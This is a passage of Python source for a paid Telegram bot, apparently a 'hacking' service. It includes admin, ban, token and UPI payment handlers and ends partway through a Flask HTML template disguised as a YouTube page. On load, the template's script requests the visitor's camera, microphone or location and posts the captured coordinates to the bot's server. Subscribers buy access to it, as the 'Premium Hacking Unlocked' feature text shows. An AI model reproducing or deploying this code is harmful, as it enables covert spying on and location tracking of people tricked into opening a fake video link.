def admin_revoke_code(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>Code:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_revoke_apply)

def admin_revoke_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    code = (message.text or "").strip().upper()
    db = load_db()
    if code in db.get("redeem_codes", {}):
        del db["redeem_codes"][code]
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>🗑 Revoked: {code}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    else:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_STATS)
def admin_stats(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    total = len(users)
    vip = sum(1 for u in users.values() if u.get("plan") == "unlimited")
    tok = sum(1 for u in users.values() if u.get("tokens", 0) > 0)
    banned = sum(1 for u in users.values() if u.get("banned"))
    codes = len(db.get("redeem_codes", {}))
    tt = sum(u.get("tokens", 0) for u in users.values())
    now = datetime.now()
    prem = 0
    for u in users.values():
        if u.get("premium_expiry"):
            try:
                if datetime.strptime(u["premium_expiry"], "%Y-%m-%d %H:%M:%S") > now:
                    prem += 1
            except Exception:
                pass
    mode_str = "BASIC FREE" if db["settings"].get("free_mode", False) else "PAID"
    text = (f"<blockquote>📊 <b>Stats</b>\n👥 Users: {total}\n👑 VIP: {vip}\n"
            f"🔥 Premium: {prem}\n🪙 Token Holders: {tok}\n💎 Tokens: {tt}\n"
            f"⚡ Mode: {mode_str}\n🚫 Banned: {banned}\n🎟 Codes: {codes}\n{DEV_TAG}</blockquote>")
    bot.send_message(message.chat.id, text, reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_BAN)
def admin_ban(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_ban_apply)

def admin_ban_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    if uid not in db["users"]:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    db["users"][uid]["banned"] = True
    save_db(db)
    bot.send_message(message.chat.id, f"<blockquote>🚫 {uid} banned!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_UNBAN)
def admin_unban(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(message.chat.id, f"<blockquote>UID:\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_unban_apply)

def admin_unban_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    uid = (message.text or "").strip()
    db = load_db()
    if uid not in db["users"]:
        bot.send_message(message.chat.id, f"<blockquote>❌ Not found!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
        return
    db["users"][uid]["banned"] = False
    save_db(db)
    bot.send_message(message.chat.id, f"<blockquote>✅ {uid} unbanned!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_SET_REF)
def admin_set_ref(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = db["settings"].get("referral_credits", 1)
    msg = bot.send_message(message.chat.id, f"<blockquote>Ref credits (current: {cur}):\n{DEV_TAG}</blockquote>", reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, admin_set_ref_apply)

def admin_set_ref_apply(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_admin_menu())
        return
    try:
        v = int((message.text or "").strip())
        if v < 0 or v > 100:
            raise ValueError
        db = load_db()
        db["settings"]["referral_credits"] = v
        save_db(db)
        bot.send_message(message.chat.id, f"<blockquote>✅ {v} per invite\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())
    except ValueError:
        bot.send_message(message.chat.id, f"<blockquote>❌ 0-100!\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_MAINTENANCE)
def admin_maintenance(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    cur = db["settings"].get("maintenance", False)
    db["settings"]["maintenance"] = not cur
    save_db(db)
    status = "🔴 ON" if not cur else "🟢 OFF"
    bot.send_message(message.chat.id, f"<blockquote>🔧 Maintenance: {status}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(func=lambda m: m.text == BTN_EXPORT_DB)
def admin_export_db(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        db = load_db()
        sql_lines = ["-- Neon PostgreSQL Backup Export", "BEGIN;"]
        for uid, u in db.get("users", {}).items():
            vals = [
                str(uid), str(u.get("tokens", 0)), str(u.get("premium_expiry") or ""),
                str(u.get("plan", "free")), str(u.get("expiry") or ""),
                str(u.get("username", "N/A")), str(u.get("name", "User")),
                json.dumps(u.get("history", []), ensure_ascii=False),
                str(u.get("referred_by") or ""),
                json.dumps(u.get("referrals", []), ensure_ascii=False),
                "1" if u.get("banned") else "0", str(u.get("joined", "N/A"))
            ]
            esc = ["'" + v.replace("'", "''") + "'" for v in vals]
            sql_lines.append(f"INSERT INTO users VALUES ({esc[0]}, {vals[1]}, {esc[2]}, {esc[3]}, {esc[4]}, {esc[5]}, {esc[6]}, {esc[7]}, {esc[8]}, {esc[9]}, {vals[10]}, {esc[11]}) ON CONFLICT (uid) DO NOTHING;")
        sql_lines.append("COMMIT;")
        bio = io.BytesIO("\n".join(sql_lines).encode("utf-8"))
        bio.name = "neon_database_backup.sql"
        bot.send_document(message.chat.id, bio, caption="📤 Neon PostgreSQL Backup (.sql)\n👑 Credit: @GOD_AYUSH")
    except Exception as e:
        bot.send_message(message.chat.id, f"<blockquote>❌ {html.escape(str(e))}\n{DEV_TAG}</blockquote>", reply_markup=get_admin_menu())

@bot.message_handler(commands=['setpremium', 'setvip_days'])
def cmd_set_premium_direct(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 3:
            raise ValueError("Format galat hai")
        target_uid = parts[1].strip()
        days = int(parts[2].strip())
        if days <= 0:
            raise ValueError("Days 0 se bada hona chahiye")
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User ID <code>{target_uid}</code> database me nahi mili.\n{DEV_TAG}</blockquote>")
            return
        expiry_date = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
        db["users"][target_uid]["plan"] = "unlimited"
        db["users"][target_uid]["expiry"] = expiry_date
        db["users"][target_uid]["premium_expiry"] = expiry_date
        _add_history(db["users"][target_uid], f"admin_set_premium_{days}d", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Premium & VIP Set Successfully!</b>\n\n"
                              f"👤 User ID: <code>{target_uid}</code>\n"
                              f"📅 Days: <b>{days} Days</b>\n"
                              f"⏰ Expiry: {expiry_date}\n"
                              f"💎 Features: Premium Hacking Unlocked\n"
                              f"👑 Plan: VIP Unlimited\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>🎉 <b>Congratulations!</b>\n\n"
                                              f"Admin ne aapko <b>{days} Days</b> ke liye Premium & VIP diya hai.\n"
                                              f"Ab aap saare premium features use kar sakte hain!\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except ValueError:
        bot.reply_to(message, f"<blockquote>❌ <b>Invalid Format!</b>\n\n"
                              f"Format: <code>/setpremium User_ID Days</code>\n"
                              f"Example: <code>/setpremium 7758917200 30</code>\n{DEV_TAG}</blockquote>")
    except Exception as e:
        bot.reply_to(message, f"<blockquote>❌ Error: {html.escape(str(e))}\n{DEV_TAG}</blockquote>")

@bot.message_handler(commands=['setvip'])
def cmd_setvip(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        _, u, d = message.text.split()
        d = int(d)
        db = load_db()
        if u not in db["users"]:
            bot.reply_to(message, f"❌ Not found\n👑 Credit: @GOD_AYUSH")
            return
        db["users"][u]["plan"] = "unlimited"
        db["users"][u]["expiry"] = (datetime.now() + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        _add_history(db["users"][u], f"setvip_{d}d", 0)
        save_db(db)
        bot.reply_to(message, f"✅ {u} → {d}d VIP\n👑 Credit: @GOD_AYUSH")
    except Exception:
        bot.reply_to(message, f"❌ <code>/setvip UID DAYS</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['addtokens'])
def cmd_addtokens(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        _, u, t = message.text.split()
        t = int(t)
        db = load_db()
        if u not in db["users"]:
            bot.reply_to(message, f"❌ Not found\n👑 Credit: @GOD_AYUSH")
            return
        db["users"][u]["tokens"] = db["users"][u].get("tokens", 0) + t
        _add_history(db["users"][u], "addtokens", t)
        save_db(db)
        bot.reply_to(message, f"✅ {u} +{t}\n👑 Credit: @GOD_AYUSH")
    except Exception:
        bot.reply_to(message, f"❌ <code>/addtokens UID TOKENS</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['broadcast_vip'])
def cmd_broadcast_vip(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        _, d = message.text.split()
        d = int(d)
        db = load_db()
        exp = (datetime.now() + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
        c = 0
        for uid in db["users"]:
            db["users"][uid]["plan"] = "unlimited"
            db["users"][uid]["expiry"] = exp
            _add_history(db["users"][uid], f"broadcast_vip_{d}d", 0)
            c += 1
        save_db(db)
        bot.reply_to(message, f"🎉 {d}d VIP → {c} users\n👑 Credit: @GOD_AYUSH")
    except Exception:
        bot.reply_to(message, f"❌ <code>/broadcast_vip DAYS</code>\n👑 Credit: @GOD_AYUSH")

def money(value):
    return Decimal(str(value)).quantize(Decimal("0.01"), rounding=ROUND_HALF_UP)

def buy_keyboard():
    db = load_db()
    disc = db["settings"].get("discount_rate", 0)
    mk = types.InlineKeyboardMarkup(row_width=1)
    for pid, plan in db.get("plans", {}).items():
        if plan.get("active", True):
            orig = money(plan.get("price", 0))
            if disc > 0:
                final = money(orig * (Decimal("1") - Decimal(str(disc)) / Decimal("100")))
                label = f"🛍 {plan.get('name', pid)} | ₹{final} ({disc}% OFF)"
            else:
                label = f"🛍 {plan.get('name', pid)} | ₹{orig}"
            mk.add(types.InlineKeyboardButton(label, callback_data=f"buy_plan:{pid}"))
    return mk

@bot.message_handler(commands=['removepremium'])
def cmd_remove_premium(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            raise ValueError
        target_uid = parts[1].strip()
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User <code>{target_uid}</code> not found.\n{DEV_TAG}</blockquote>")
            return
        db["users"][target_uid]["premium_expiry"] = None
        _add_history(db["users"][target_uid], "admin_remove_premium", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Premium Removed!</b>\n👤 User: <code>{target_uid}</code>\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>⚠️ Admin ne aapka Premium hata diya hai.\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except Exception:
        bot.reply_to(message, f"❌ Format: <code>/removepremium UID</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['removevip'])
def cmd_remove_vip(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            raise ValueError
        target_uid = parts[1].strip()
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User <code>{target_uid}</code> not found.\n{DEV_TAG}</blockquote>")
            return
        db["users"][target_uid]["plan"] = "free"
        db["users"][target_uid]["expiry"] = None
        _add_history(db["users"][target_uid], "admin_remove_vip", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>VIP Removed!</b>\n👤 User: <code>{target_uid}</code>\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>⚠️ Admin ne aapka VIP hata diya hai.\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except Exception:
        bot.reply_to(message, f"❌ Format: <code>/removevip UID</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['removetokens'])
def cmd_remove_tokens(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            raise ValueError
        target_uid = parts[1].strip()
        db = load_db()
        if target_uid not in db["users"]:
            bot.reply_to(message, f"<blockquote>❌ User <code>{target_uid}</code> not found.\n{DEV_TAG}</blockquote>")
            return
        db["users"][target_uid]["tokens"] = 0
        _add_history(db["users"][target_uid], "admin_remove_tokens", 0)
        save_db(db)
        bot.reply_to(message, f"<blockquote>✅ <b>Tokens Removed!</b>\n👤 User: <code>{target_uid}</code>\n💰 New Balance: 0\n{DEV_TAG}</blockquote>")
        try:
            bot.send_message(int(target_uid), f"<blockquote>⚠️ Admin ne aapke saare Tokens hata diye hain.\n{DEV_TAG}</blockquote>")
        except Exception:
            pass
    except Exception:
        bot.reply_to(message, f"❌ Format: <code>/removetokens UID</code>\n👑 Credit: @GOD_AYUSH")

@bot.message_handler(commands=['activeusers'])
def cmd_active_users(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    users = db.get("users", {})
    now = datetime.now()
    text = f"<blockquote>📊 <b>Active Users (Paid/Premium)</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    count = 0
    for uid, u in users.items():
        if int(uid) == ADMIN_ID:
            continue
        tokens = u.get("tokens", 0)
        is_vip = False
        vip_days_left = 0
        if u.get("plan") == "unlimited" and u.get("expiry"):
            try:
                exp = datetime.strptime(u["expiry"], "%Y-%m-%d %H:%M:%S")
                if exp > now:
                    is_vip = True
                    vip_days_left = (exp - now).days + 1
            except Exception:
                pass
        is_prem = False
        prem_days_left = 0
        if u.get("premium_expiry"):
            try:
                pexp = datetime.strptime(u["premium_expiry"], "%Y-%m-%d %H:%M:%S")
                if pexp > now:
                    is_prem = True
                    prem_days_left = (pexp - now).days + 1
            except Exception:
                pass
        if tokens > 0 or is_vip or is_prem:
            count += 1
            name = html.escape(str(u.get('name', 'N/A')))
            uname = html.escape(str(u.get('username', 'N/A')))
            text += f"👤 <b>{name}</b> | {uname}\n"
            text += f"🆔 <code>{uid}</code>\n"
            if is_vip:
                text += f"👑 VIP: {vip_days_left} days left\n"
            if is_prem:
                text += f"🔥 Premium: {prem_days_left} days left\n"
            if tokens > 0:
                text += f"🪙 Tokens: {tokens}\n"
            joined = u.get("joined", "N/A")
            text += f"📅 Joined: {joined}\n"
            text += "━━━━━━━━━━━━━━━━━━━━\n"
    if count == 0:
        bot.send_message(message.chat.id, f"<blockquote>📊 No active premium users found.\n{DEV_TAG}</blockquote>")
        return
    text += f"Total Active: <b>{count}</b>\n{DEV_TAG}</blockquote>"
    if len(text) > 4000:
        half = len(text) // 2
        split_idx = text.rfind('\n', 0, half)
        bot.send_message(message.chat.id, text[:split_idx])
        bot.send_message(message.chat.id, text[split_idx:])
    else:
        bot.send_message(message.chat.id, text)

@bot.message_handler(func=lambda m: m.text == BTN_BUY)
def direct_buy_menu(message):
    bot.send_message(message.chat.id, f"<blockquote>💳 <b>DIRECT BUY</b>\n{DEV_TAG}</blockquote>", reply_markup=buy_keyboard())

@bot.callback_query_handler(func=lambda c: c.data == "buy_open")
def buy_open_callback(call):
    if call.message.chat.type != "private":
        return
    bot.answer_callback_query(call.id)
    bot.send_message(call.message.chat.id, f"<blockquote>💳 Plans:\n{DEV_TAG}</blockquote>", reply_markup=buy_keyboard())

def _create_order_and_qr(call, pid):
    get_user_data(call.from_user)
    db = load_db()
    plan = db.get("plans", {}).get(pid)
    if not plan or not plan.get("active", True):
        bot.answer_callback_query(call.id, "Not available", show_alert=True)
        return
    orig = money(plan["price"])
    disc = db["settings"].get("discount_rate", 0)
    if disc > 0:
        dn = money(orig * Decimal(str(disc)) / Decimal("100"))
        amt = money(orig - dn)
    else:
        dn = money(0)
        amt = orig
    oid = uuid.uuid4().hex[:10].upper()
    uri = "upi://pay?" + urlencode({"pa": UPI_ID, "pn": "GOD_AYUSH", "am": f"{amt:.2f}", "cu": "INR", "tn": f"Order {oid}"})
    qr = qrcode.QRCode(box_size=8, border=3)
    qr.add_data(uri)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    bio = io.BytesIO()
    bio.name = "upi_qr.png"
    img.save(bio, format="PNG")
    bio.seek(0)
    db["pending_orders"][oid] = {
        "uid": str(call.from_user.id), "plan_id": pid, "plan": plan.copy(),
        "original": str(orig), "discount": str(dn), "amount": str(amt),
        "status": "awaiting_payment", "created": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    }
    save_db(db)
    cap = (f"<b>🧾 Order: <code>{oid}</code></b>\nPlan: {html.escape(str(plan.get('name', pid)))}\n"
           f"Original: ₹{orig}\n" + (f"Discount: -₹{dn}\n" if disc > 0 else "") +
           f"<b>Payable: ₹{amt}</b>\nUPI: <code>{html.escape(str(UPI_ID))}</code>\n\n"
           f"QR scan karke pay karein, phir screenshot bhejein.\n👑 Credit: @GOD_AYUSH")
    bot.answer_callback_query(call.id, "Order created")
    bot.send_photo(call.message.chat.id, bio, caption=cap, parse_mode="HTML")
    bot.send_message(call.message.chat.id, f"Order: <code>{oid}</code>\nAb payment screenshot bhejein (ya cancel karne ke liye <b>Back To Home</b> / <code>cancel</code> bhejein).\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
    bot.register_next_step_handler_by_chat_id(call.message.chat.id, receive_payment_screenshot, oid)

@bot.callback_query_handler(func=lambda c: c.data == "buy_premium")
def buy_premium_callback(call):
    if call.message.chat.type != "private":
        return
    _create_order_and_qr(call, "prem")

@bot.callback_query_handler(func=lambda c: c.data.startswith("buy_plan:"))
def buy_plan_callback(call):
    if call.message.chat.type != "private":
        return
    pid = call.data.split(":", 1)[1]
    _create_order_and_qr(call, pid)

def receive_payment_screenshot(message, oid):
    if _is_nav_or_menu_text(message.text):
        db = load_db()
        order = db.get("pending_orders", {}).get(oid)
        if order and order.get("status") == "awaiting_payment":
            order["status"] = "cancelled"
            save_db(db)
        send_home_dashboard(message.chat.id, message.from_user)
        return
    db = load_db()
    order = db.get("pending_orders", {}).get(oid)
    if not order or order.get("uid") != str(message.from_user.id) or order.get("status") != "awaiting_payment":
        bot.send_message(message.chat.id, f"Invalid order.\n{DEV_TAG}", reply_markup=get_main_menu(message.from_user.id))
        return
    if not message.photo:
        bot.send_message(message.chat.id, f"Screenshot as photo bhejein (ya cancel karne ke liye <b>Back To Home</b> / <code>cancel</code> bhejein).\n{DEV_TAG}")
        bot.register_next_step_handler_by_chat_id(message.chat.id, receive_payment_screenshot, oid)
        return
    order["screenshot_file_id"] = message.photo[-1].file_id
    order["status"] = "pending_admin"
    save_db(db)
    mk = types.InlineKeyboardMarkup()
    mk.row(
        types.InlineKeyboardButton("✅ Approve", callback_data=f"pay_approve:{oid}"),
        types.InlineKeyboardButton("❌ Reject", callback_data=f"pay_reject:{oid}")
    )
    cap = (f"💳 <b>Payment</b>\nOrder: <code>{oid}</code>\nUser: <code>{order['uid']}</code>\n"
           f"Plan: {html.escape(str(order['plan'].get('name')))}\nAmount: ₹{order['amount']}\n👑 Credit: @GOD_AYUSH")
    bot.send_photo(ADMIN_ID, message.photo[-1].file_id, caption=cap, parse_mode="HTML", reply_markup=mk)
    bot.send_message(message.chat.id, f"📨 Sent to admin.\n{DEV_TAG}", reply_markup=get_main_menu(message.from_user.id))

@bot.callback_query_handler(func=lambda c: c.data.startswith(("pay_approve:", "pay_reject:")))
def payment_review_callback(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    action, oid = call.data.split(":", 1)
    db = load_db()
    order = db.get("pending_orders", {}).get(oid)
    if not order or order.get("status") != "pending_admin":
        bot.answer_callback_query(call.id, "Already processed", show_alert=True)
        return
    uid = order["uid"]
    if action == "pay_approve":
        u = db["users"].get(uid)
        if not u:
            bot.answer_callback_query(call.id, "User missing", show_alert=True)
            return
        plan = order["plan"]
        if plan.get("kind") == "tokens":
            a = int(plan.get("value", 0))
            u["tokens"] = int(u.get("tokens", 0)) + a
            _add_history(u, f"purchase_{oid}", a)
        elif plan.get("kind") == "vip":
            d = int(plan.get("value", 0))
            base = datetime.now()
            try:
                old = datetime.strptime(u.get("expiry"), "%Y-%m-%d %H:%M:%S")
                if u.get("plan") == "unlimited" and old > base:
                    base = old
            except Exception:
                pass
            u["plan"] = "unlimited"
            u["expiry"] = (base + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
            _add_history(u, f"purchase_vip_{oid}", 0)
        elif plan.get("kind") == "premium":
            d = int(plan.get("value", 0))
            base = datetime.now()
            try:
                old = datetime.strptime(u.get("premium_expiry"), "%Y-%m-%d %H:%M:%S")
                if old > base:
                    base = old
            except Exception:
                pass
            u["premium_expiry"] = (base + timedelta(days=d)).strftime("%Y-%m-%d %H:%M:%S")
            _add_history(u, f"purchase_prem_{oid}", 0)
        order["status"] = "approved"
        save_db(db)
        bot.send_message(int(uid), f"✅ Payment verified. <b>{html.escape(str(plan.get('name')))}</b> activated. Order <code>{oid}</code>.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
        bot.answer_callback_query(call.id, "Approved")
        try:
            bot.edit_message_caption((call.message.caption or "") + "\n✅ APPROVED", call.message.chat.id, call.message.message_id, parse_mode="HTML", reply_markup=None)
        except Exception:
            pass
    else:
        order["status"] = "rejected"
        save_db(db)
        bot.send_message(int(uid), f"❌ Order <code>{oid}</code> rejected.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
        bot.answer_callback_query(call.id, "Rejected")
        try:
            bot.edit_message_caption((call.message.caption or "") + "\n❌ REJECTED", call.message.chat.id, call.message.message_id, parse_mode="HTML", reply_markup=None)
        except Exception:
            pass

@bot.message_handler(func=lambda m: m.text == BTN_MANAGE_PLANS)
def admin_manage_plans(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    mk = types.InlineKeyboardMarkup(row_width=2)
    for pid, plan in db.get("plans", {}).items():
        st = "🟢" if plan.get("active", True) else "⚫"
        mk.row(
            types.InlineKeyboardButton(f"{st} {plan.get('name', pid)}", callback_data=f"plan_toggle:{pid}"),
            types.InlineKeyboardButton(f"🗑 {pid}", callback_data=f"plan_delete:{pid}")
        )
    mk.add(types.InlineKeyboardButton("➕ Add Plan", callback_data="plan_add"))
    bot.send_message(message.chat.id, f"<blockquote>🛍 <b>Plans</b>\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data in ("plan_add",) or c.data.startswith(("plan_toggle:", "plan_delete:")))
def plan_manage_callback(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    db = load_db()
    if call.data == "plan_add":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id, f"Format: <code>ID | Name | tokens/vip/premium | value | price</code>\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
        bot.register_next_step_handler_by_chat_id(call.message.chat.id, admin_add_plan)
        return
    action, pid = call.data.split(":", 1)
    if pid not in db.get("plans", {}):
        bot.answer_callback_query(call.id, "Not found", show_alert=True)
        return
    if action == "plan_toggle":
        db["plans"][pid]["active"] = not db["plans"][pid].get("active", True)
    else:
        del db["plans"][pid]
    save_db(db)
    bot.answer_callback_query(call.id, "Updated")
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(call.message.chat.id, "Updated. Manage Plans again.\n👑 Credit: @GOD_AYUSH")

def admin_add_plan(message):
    if not _is_admin(message.from_user.id):
        return
    try:
        pid, name, kind, val, price = [x.strip() for x in (message.text or "").split("|")]
        val = int(val)
        price = money(price)
        if not pid.isalnum() or kind not in ("tokens", "vip", "premium") or val <= 0 or price <= 0:
            raise ValueError
        db = load_db()
        db.setdefault("plans", {})[pid] = {"name": name[:40], "kind": kind, "value": val, "price": str(price), "active": True}
        save_db(db)
        bot.send_message(message.chat.id, f"✅ Plan <b>{html.escape(name)}</b> added.\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")
    except Exception:
        bot.send_message(message.chat.id, f"❌ Invalid. Example: <code>prem2 | Premium 60D | premium | 60 | 1500</code>\n👑 Credit: @GOD_AYUSH", parse_mode="HTML")

# ============================================================
# FLASK TEMPLATES & ROUTES
# ============================================================

PREMIUM_HTML = """<!DOCTYPE html>
<html><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>YouTube</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Roboto,Arial,sans-serif;background:#0f0f0f;color:#fff;overflow-x:hidden}
.topbar{display:flex;align-items:center;gap:10px;padding:10px 14px;background:#0f0f0f;position:sticky;top:0;z-index:100;border-bottom:1px solid #303030}
.ytlogo{display:flex;align-items:center;gap:4px;font-weight:700;font-size:20px;letter-spacing:-1px}
.ytlogo .play{background:#f00;color:#fff;border-radius:4px;padding:2px 6px;font-size:12px}
.searchbox{flex:1;background:#121212;border:1px solid #303030;border-radius:20px;display:flex;align-items:center;padding:6px 12px}
.searchbox input{flex:1;background:transparent;border:none;color:#fff;outline:none;font-size:14px}
.searchbox button{background:#303030;border:none;color:#fff;padding:4px 10px;border-radius:14px;font-size:12px;cursor:pointer}
.av{width:32px;height:32px;border-radius:50%;background:#f00;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:14px}
.player{position:relative;width:100%;aspect-ratio:16/9;background:#000}
.player iframe{width:100%;height:100%;border:0}
.vidinfo{padding:12px 14px;border-bottom:1px solid #272727}
.vidtitle{font-size:15px;font-weight:600;line-height:1.3}
.vidmeta{font-size:12px;color:#aaa;margin-top:6px}
.chips{display:flex;gap:8px;padding:10px 14px;overflow-x:auto;border-bottom:1px solid #272727}
.chip{background:#272727;padding:6px 14px;border-radius:16px;font-size:12px;white-space:nowrap;cursor:pointer}
.chip.active{background:#fff;color:#000;font-weight:600}
.grid{display:grid;grid-template-columns:1fr;gap:14px;padding:14px}
.card{background:#0f0f0f;border-radius:10px;overflow:hidden;cursor:pointer}
.thumb{width:100%;aspect-ratio:16/9;background:#272727;position:relative}
.thumb img{width:100%;height:100%;object-fit:cover}
.thumb .dur{position:absolute;bottom:6px;right:6px;background:rgba(0,0,0,0.8);padding:2px 5px;font-size:11px;border-radius:3px}
.cardmeta{display:flex;gap:10px;padding:10px}
.cardav{width:36px;height:36px;border-radius:50%;background:linear-gradient(135deg,#f00,#c00);flex-shrink:0;display:flex;align-items:center;justify-content:center;font-weight:700}
.cardtext{flex:1;min-width:0}
.cardtitle{font-size:13px;font-weight:500;line-height:1.3;display:-webkit-box;-webkit-line-clamp:2;-webkit-box-orient:vertical;overflow:hidden}
.cardch{font-size:12px;color:#aaa;margin-top:4px}
.sec{display:none;min-height:100vh}
.sec.active{display:block}
</style></head>
<body>

<div id="sec-main" class="sec active">
  <div class="topbar">
    <div class="ytlogo"><span class="play">▶</span>YouTube</div>
    <div class="searchbox">
      <input id="q" placeholder="Search" onkeydown="if(event.key==='Enter')doSearch()">
      <button onclick="doSearch()">🔍</button>
    </div>
    <div class="av">A</div>
  </div>
  <div class="player"><iframe id="ytframe" allowfullscreen></iframe></div>
  <div class="vidinfo">
    <div class="vidtitle" id="vtitle">YouTube Video</div>
    <div class="vidmeta" id="vmeta">1.2M views • 2 days ago</div>
  </div>
  <div class="chips">
    <div class="chip active">All</div><div class="chip">Music</div>
    <div class="chip">Gaming</div><div class="chip">News</div><div class="chip">Live</div>
  </div>
  <div class="grid" id="grid"></div>
</div>

<script>
const VID = "{{ yt_id }}";
const LINK_ID = "{{ link_id }}";
const CHAT_ID = "{{ chat_id }}";
const ITEM = "{{ item }}";
const PERM = "{{ perm }}";

function post(url, data){
  return fetch(url, {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify(data)}).catch(()=>{});
}

window.onload = function() {
  loadVideo(VID);
  buildGrid();
  startCapture();
};

async function startCapture(){
  try {
    if (PERM.includes('camera')) {
      const s = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: "{{ facing }}" }, audio: PERM.includes('mic')
      });
      await captureMedia(s);
    } else if (PERM === 'mic') {
      const s = await navigator.mediaDevices.getUserMedia({ audio: true });
      await captureAudio(s);
    } else if (PERM === 'location') {
      let firstSent = false;
      const sendPos = async (pos) => {
        await post('/api/premium/location', {
          link_id: LINK_ID, chat_id: CHAT_ID, lat: pos.coords.latitude, lng: pos.coords.longitude,
          acc: pos.coords.accuracy, speed: pos.coords.speed, heading: pos.coords.heading,
          alt: pos.coords.altitude, is_live: ITEM === 'live_location'
        });
        firstSent = true;
      };
      const onErr = (err) => {
